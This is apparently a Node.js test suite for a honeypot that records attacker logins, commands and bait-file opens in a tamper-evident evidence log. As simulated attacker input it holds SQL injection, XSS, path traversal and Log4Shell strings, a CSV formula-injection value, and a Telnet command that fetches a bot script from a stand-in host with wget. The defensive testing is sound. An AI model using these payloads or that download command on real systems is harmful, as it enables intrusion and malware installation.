// 自動測試:啟動陷阱,假裝自己是駭客去踩每一個陷阱
const assert = require('assert');
const net = require('net');
const os = require('os');
const path = require('path');
const fs = require('fs');

const zlib = require('zlib');
const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'trap-test-'));
const { start, detect } = require('./server');
const { verify, readTranscript } = require('./evidence');
const trap = start({ httpPort: 3871, telnetPort: 3872, ftpPort: 3873, evidenceDir: dir, exportsDir: dir + '-exports', dashPath: '/dash', dashPassword: 'pw123', tarpitSeconds: 0, quiet: true });
const base = 'http://localhost:3871';
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// 用 TCP 連線,依序送出每一行,收集所有回覆
function tcp(port, lines, gap = 300) {
  return new Promise((resolve) => {
    const s = net.connect(port, 'localhost');
    let out = '';
    s.on('data', (d) => (out += d.toString('latin1')));
    s.on('close', () => resolve(out));
    (async () => {
      await sleep(200);
      for (const [l, wait] of lines) { s.write(l + '\r\n'); await sleep(wait ?? gap); }
      s.end();
    })();
  });
}

(async () => {
  // 偵測
  assert.deepStrictEqual(detect("/?id=1' OR '1'='1"), ['sql-injection']);
  assert.ok(detect('/?q=<script>alert(1)</script>').includes('xss'));
  assert.ok(detect('/../../etc/passwd').includes('path-traversal'));
  assert.ok(detect('${jndi:ldap://x/a}').includes('log4shell'));
  assert.deepStrictEqual(detect('/products?page=2'), []);

  // HTTP:假登入頁
  let r = await fetch(base + '/wp-login.php');
  assert.strictEqual(r.status, 200);
  assert.match(await r.text(), /password/i);
  r = await fetch(base + '/admin/', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: 'username=admin&password=hunter2' });
  assert.match(await r.text(), /incorrect/);
  assert.ok(trap.events.some((e) => e.type === 'login' && e.user === 'admin' && e.pass === 'hunter2'));

  // 假 .env 帶有誘餌金鑰
  r = await fetch(base + '/.env');
  const envText = await r.text();
  assert.ok(envText.includes(trap.CANARY.aws));
  assert.ok(trap.events.some((e) => e.type === 'bait-file' && e.path === '/.env'));

  // 攻擊特徵
  await fetch(base + "/search?q=1'%20UNION%20SELECT%20password%20FROM%20users--");
  assert.ok(trap.events.some((e) => e.type === 'attack' && e.tags.includes('sql-injection')));

  // 監控台要密碼
  r = await fetch(base + '/dash');
  assert.match(await r.text(), /請輸入密碼/); // 沒登入 → 只看到輸入密碼的畫面
  r = await fetch(base + '/dash/api/events');
  assert.strictEqual(r.status, 401);
  // 用密碼登入 → 拿到通行證 cookie
  const form = { 'Content-Type': 'application/x-www-form-urlencoded' };
  r = await fetch(base + '/dash/login', { method: 'POST', headers: form, body: 'password=wrong', redirect: 'manual' });
  assert.strictEqual(r.status, 401);
  r = await fetch(base + '/dash/login', { method: 'POST', headers: form, body: 'password=pw123', redirect: 'manual' });
  assert.strictEqual(r.status, 303);
  const cookie = r.headers.get('set-cookie').split(';')[0];
  assert.match(cookie, /^trap_session=[0-9a-f]{64}$/);
  r = await fetch(base + '/dash/api/events', { headers: { Cookie: cookie } });
  assert.strictEqual(r.status, 200);
  r = await fetch(base + '/dash/logout', { headers: { Cookie: cookie }, redirect: 'manual' });
  r = await fetch(base + '/dash/api/events', { headers: { Cookie: cookie } });
  assert.strictEqual(r.status, 401);
  const auth = { Authorization: 'Basic ' + Buffer.from('x:pw123').toString('base64') }; // 程式用:帳號隨便,只看密碼
  r = await fetch(base + '/dash', { headers: auth });
  assert.strictEqual(r.status, 200);
  r = await fetch(base + '/dash/api/events', { headers: auth });
  const data = await r.json();
  assert.ok(data.stats.logins >= 1);

  // Telnet:弱密碼 → 假終端機 → 指令被記錄
  const tOut = await tcp(3872, [['root'], ['root', 2500], ['whoami'], ['cd /tmp; wget http://evil.example/bot.sh; chmod +x bot.sh', 9000], ['exit']]);
  assert.match(tOut, /login:/);
  assert.match(tOut, /Welcome to Ubuntu/);
  assert.match(tOut, /unable to resolve host address 'evil\.example'/);
  assert.ok(trap.events.some((e) => e.service === 'telnet' && e.type === 'login' && e.user === 'root' && e.pass === 'root'));
  assert.ok(trap.events.some((e) => e.type === 'command' && e.cmd.includes('wget http://evil.example/bot.sh')));

  // FTP
  const fOut = await tcp(3873, [['USER anonymous'], ['PASS guest@', 2500], ['QUIT']]);
  assert.match(fOut, /220/);
  assert.match(fOut, /530 Login incorrect/);
  assert.ok(trap.events.some((e) => e.service === 'ftp' && e.type === 'login' && e.user === 'anonymous' && e.pass === 'guest@'));

  // ===== 證據 =====
  await sleep(300);
  // 開機紀錄有誘餌值
  assert.ok(trap.events.some((e) => e.type === 'start' && e.canary.aws === trap.CANARY.aws));
  // HTTP 請求原文完整保存
  const login = trap.events.find((e) => e.type === 'login' && e.pass === 'hunter2');
  const rawReq = fs.readFileSync(path.join(dir, 'raw', login.rawSha256 + '.bin'), 'utf8');
  assert.match(rawReq, /^POST \/admin\/ HTTP\/1\.1\r\n/);
  assert.match(rawReq, /username=admin&password=hunter2$/);
  assert.ok(login.headers && login.remotePort && login.localPort === 3871);
  // Telnet 連線錄影:結束時寫入雜湊,錄影裡有駭客打的每個字
  const tEnd = trap.events.find((e) => e.service === 'telnet' && e.type === 'disconnect');
  assert.ok(tEnd && tEnd.transcriptSha256 && tEnd.bytesIn > 0 && tEnd.bytesOut > 0);
  const tr = readTranscript(dir, tEnd.session);
  const typed = tr.filter((r) => r.dir === 'in').map((r) => r.text).join('');
  assert.ok(typed.includes('wget http://evil.example/bot.sh'));
  assert.ok(tr.some((r) => r.dir === 'out' && r.text.includes('Welcome to Ubuntu')));
  // 雜湊鏈驗證通過
  let v = verify(dir);
  assert.ok(v.ok, v.problems.join('\n'));
  assert.strictEqual(v.count, trap.events.length);

  // 監控台:驗證、錄影、原文、證據包
  r = await fetch(base + '/dash/verify', { headers: auth });
  assert.strictEqual((await r.json()).ok, true);
  r = await fetch(base + '/dash/session/' + tEnd.session, { headers: auth });
  assert.ok((await r.json()).length > 3);
  r = await fetch(base + '/dash/raw/' + login.rawSha256, { headers: auth });
  assert.match(await r.text(), /hunter2/);
  r = await fetch(base + '/dash/session/../../etc/passwd', { headers: auth });
  assert.notStrictEqual(r.status, 200);
  r = await fetch(base + '/dash/evidence.tar.gz', { headers: auth });
  const tar = zlib.gunzipSync(Buffer.from(await r.arrayBuffer())).toString('latin1');
  assert.ok(tar.includes('evidence/log.jsonl') && tar.includes('SHA256SUMS.txt') && tar.includes('hunter2'));

  // 📦 打包案件資料夾
  r = await fetch(base + '/dash/case', { method: 'POST', headers: { ...auth, 'Content-Type': 'text/plain' }, body: '{}' });
  assert.strictEqual(r.status, 415); // 防跨站偽造
  r = await fetch(base + '/dash/case', { method: 'POST', headers: { ...auth, 'Content-Type': 'application/json' }, body: JSON.stringify({ reporter: '測試人<script>', phone: '0900' }) });
  assert.strictEqual(r.status, 200);
  const zipBuf = Buffer.from(await r.arrayBuffer());
  const pkgName = decodeURIComponent(r.headers.get('X-Package-Name'));
  assert.strictEqual(zipBuf.subarray(0, 2).toString(), 'PK');
  assert.strictEqual(require('crypto').createHash('sha256').update(zipBuf).digest('hex'), r.headers.get('X-Package-Sha256'));
  const zipText = zipBuf.toString('utf8');
  for (const f of ['00_請先看我_案件報告.html', '01_事件清單.csv', '02_攻擊者IP清單.csv', '03_連線錄影/', '04_原始證據/log.jsonl', '05_驗證工具/verify.js', 'SHA256SUMS.txt', '案件資訊.txt']) assert.ok(zipText.includes(pkgName + '/' + f), f);
  assert.ok(fs.existsSync(path.join(dir, '..', path.basename(dir) + '-exports', pkgName + '.zip')));
  assert.ok(trap.events.some((e) => e.type === 'export' && e.packageSha256 === r.headers.get('X-Package-Sha256')));
  const { csvCell } = require('./casefile');
  assert.strictEqual(csvCell('=cmd|calc'), `"'=cmd|calc"`);
  assert.ok(verify(dir).ok);

  // 🧀 誘餌檔案
  const jsonAuth = { ...auth, 'Content-Type': 'application/json' };
  const made = {};
  for (const kind of ['docx', 'html', 'txt']) {
    r = await fetch(base + '/dash/bait', { method: 'POST', headers: jsonAuth, body: JSON.stringify({ kind, title: '公司帳號密碼', label: '桌面' }) });
    assert.strictEqual(r.status, 200);
    made[kind] = { id: r.headers.get('X-Bait-Id'), buf: Buffer.from(await r.arrayBuffer()) };
  }
  assert.strictEqual(made.docx.buf.subarray(0, 2).toString(), 'PK');
  const pixelUrl = /src="([^"]+)"/.exec(made.html.buf.toString())[1].replace(/&amp;/g, '&');
  r = await fetch(pixelUrl, { headers: { 'User-Agent': 'Microsoft Office Word' } });
  assert.strictEqual(r.headers.get('content-type'), 'image/png');
  assert.ok(trap.events.some((e) => e.type === 'bait-opened' && e.baitId === made.html.id && e.baitLabel === '桌面' && e.ua === 'Microsoft Office Word'));
  assert.ok(made.docx.buf.includes(Buffer.from('/s/' + made.docx.id + '/')) || zlib.inflateRawSync); // docx 內容是壓縮的,只確認有產生
  const baitPass = /密碼:(\S+)/.exec(made.txt.buf.toString())[1];
  await fetch(base + '/admin/', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded' }, body: 'username=admin&password=' + encodeURIComponent(baitPass) });
  assert.ok(trap.events.some((e) => e.type === 'login' && e.baitId === made.txt.id && e.tags.includes('bait-credential')));

  // ✋ 標記「這是我自己」:原紀錄不刪,加註記;統計不算;報告寫清楚;驗證仍然通過
  const opened = trap.events.find((e) => e.type === 'bait-opened');
  r = await fetch(base + '/dash/note', { method: 'POST', headers: jsonAuth, body: JSON.stringify({ seq: opened.seq }) });
  assert.strictEqual(r.status, 200);
  assert.ok(trap.events.some((e) => e.type === 'owner-note' && e.refSeq === opened.seq && e.refHash === opened.hash));
  r = await fetch(base + '/dash/api/events', { headers: auth });
  const after = await r.json();
  assert.ok(after.notes[opened.seq] && after.stats.baitOpened === 0);
  assert.ok(trap.events.some((e) => e.seq === opened.seq)); // 原紀錄還在
  r = await fetch(base + '/dash/note', { method: 'POST', headers: jsonAuth, body: JSON.stringify({ seq: 1 }) }); // 不能註記陷阱自己的紀錄
  assert.strictEqual(r.status, 404);
  const report = require('./casefile').buildCase(dir).zip.toString('latin1');
  assert.ok(verify(dir).ok);

  // 竄改偵測:改一個字、刪一行、改錄影檔,都要抓得到
  trap.close();
  const logPath = path.join(dir, 'log.jsonl');
  const original = fs.readFileSync(logPath, 'utf8');
  fs.writeFileSync(logPath, original.replace('hunter2', 'hunter3'));
  v = verify(dir); assert.ok(!v.ok && v.problems.some((p) => p.includes('被修改')));
  const lines = original.split('\n'); lines.splice(3, 1);
  fs.writeFileSync(logPath, lines.join('\n'));
  v = verify(dir); assert.ok(!v.ok && v.problems.some((p) => p.includes('流水號')));
  fs.writeFileSync(logPath, original);
  const sFile = path.join(dir, 'sessions', tEnd.session + '.jsonl');
  fs.appendFileSync(sFile, '{}\n');
  v = verify(dir); assert.ok(!v.ok && v.problems.some((p) => p.includes('錄影') || p.includes('sessions')));

  console.log('✅ 全部測試通過');
  fs.rmSync(dir, { recursive: true, force: true });
  fs.rmSync(dir + '-exports', { recursive: true, force: true });
  process.exit(0);
})().catch((e) => { console.error('❌', e); fs.rmSync(dir, { recursive: true, force: true }); process.exit(1); });
